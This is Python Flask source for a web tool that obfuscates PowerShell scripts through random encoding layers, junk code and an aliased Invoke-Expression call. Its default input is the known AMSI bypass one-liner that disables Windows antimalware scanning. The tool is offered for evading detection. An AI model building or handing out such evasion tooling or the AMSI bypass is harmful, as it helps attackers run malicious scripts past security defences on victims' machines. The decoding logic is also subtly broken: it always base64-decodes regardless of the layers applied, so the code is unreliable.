from flask import Flask, render_template_string, request
import random
import re
import base64
import string

app = Flask(__name__)

# ----------------------------- #
#       Obfuscation Logic      #
# ----------------------------- #

def random_varname(length=8):
    return ''.join(random.choices(string.ascii_letters, k=length))

def fragment_string(s):
    return '+'.join(f'"{c}"' for c in s)

def split_string_array(s):
    arr = ','.join(f'"{c}"' for c in s)
    return f'-join @({arr})'

def junk_code():
    junk_vars = [random_varname() for _ in range(random.randint(1, 3))]
    lines = []
    for var in junk_vars:
        value = random.choice(['1', '"junk"', "'ignore'", 'Get-Random'])
        lines.append(f'${var} = {value};')
    return ' '.join(lines)

def obfuscate_payload(payload):
    layers = [payload]
    for _ in range(random.randint(1, 3)):
        method = random.choice(['base64', 'reverse', 'hex', 'split'])
        val = layers[-1]
        if method == 'base64':
            val = base64.b64encode(val.encode()).decode()
        elif method == 'reverse':
            val = val[::-1]
        elif method == 'hex':
            val = ''.join(f'{ord(c):02x}' for c in val)
        elif method == 'split':
            val = split_string_array(val)
            return val
        layers.append(val)

    final = layers[-1]
    encoded_var = random_varname()
    decode_var = random_varname()
    decode_chain = f'${encoded_var} = "{final}"; '

    if layers[1] != payload and layers[0] == base64.b64encode(payload.encode()).decode()[::-1]:
        decode_chain += (
            f'${decode_var} = ${encoded_var}.ToCharArray(); '
            f'[array]::Reverse(${decode_var}); '
            f'${encoded_var} = -join ${decode_var}; '
        )

    decode_chain += (
        f'[System.Text.Encoding]::UTF8.GetString('
        f'[System.Convert]::FromBase64String(${encoded_var}))'
    )

    return decode_chain

def full_script_obfuscation(original_script):
    obf_payload = obfuscate_payload(original_script)
    exec_method = random.choice([
        fragment_string("Invoke-Expression"),
        fragment_string("iex"),
        fragment_string("&")
    ])
    alias_name = random_varname()
    output_var = random_varname()

    return (
        f'{junk_code()} '
        f'${output_var} = {obf_payload}; '
        f'$runner = {exec_method}; '
        f'New-Alias -Name {alias_name} -Value $runner -Force; '
        f'{alias_name} ${output_var};'
    )

# ----------------------------- #
#        Web Interface         #
# ----------------------------- #

TEMPLATE = '''
<!DOCTYPE html>
<html class="bg-[#282a36] text-[#f8f8f2]" lang="en">
<head>
  <meta charset="UTF-8" />
  <title>PowerShell Obfuscator</title>
  <script>
    function copyToClipboard() {
      var copyText = document.getElementById("output");
      navigator.clipboard.writeText(copyText.textContent).then(() => alert("Copied!"));
    }
  </script>
  <style>
    body {
      font-family: monospace;
      background-color: #282a36;
      color: #f8f8f2;
      max-width: 900px;
      margin: 2rem auto;
      padding: 1rem 2rem;
    }
    textarea {
      width: 100%;
      height: 200px;
      background-color: #44475a;
      border: none;
      border-radius: 6px;
      color: #f8f8f2;
      font-size: 14px;
      padding: 12px;
      resize: vertical;
    }
    button {
      background-color: #50fa7b;
      border: none;
      padding: 10px 20px;
      font-weight: bold;
      border-radius: 6px;
      cursor: pointer;
      color: #000;
      margin-top: 1rem;
    }
    pre {
      background-color: #44475a;
      border-radius: 6px;
      padding: 1rem;
      overflow-x: auto;
      white-space: pre-wrap;
      word-break: break-word;
    }
    h1 { font-size: 2rem; margin-bottom: 1rem; }
    h2 { margin-top: 2rem; font-weight: 600; }
  </style>
</head>
<body>
  <h1>PowerShell Obfuscator</h1>
  <form method="POST">
    <textarea name="script_input" placeholder="Paste your PowerShell script here...">{{ default_script }}</textarea><br />
    <button type="submit">Obfuscate Script</button>
  </form>

  {% if obfuscated %}
    <h2>Obfuscated Script:</h2>
    <pre id="output">{{ obfuscated }}</pre>
    <button onclick="copyToClipboard()">Copy to Clipboard</button>
  {% endif %}
</body>
</html>
'''

@app.route('/', methods=['GET', 'POST'])
def index():
    default_script = "silky rocks" if app.debug else """[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"""
    obfuscated = ''
    if request.method == 'POST':
        script = request.form.get('script_input', '').strip()
        if script:
            obfuscated = full_script_obfuscation(script)
    return render_template_string(TEMPLATE, obfuscated=obfuscated, default_script=default_script)


if __name__ == '__main__':
    app.run(debug=True)
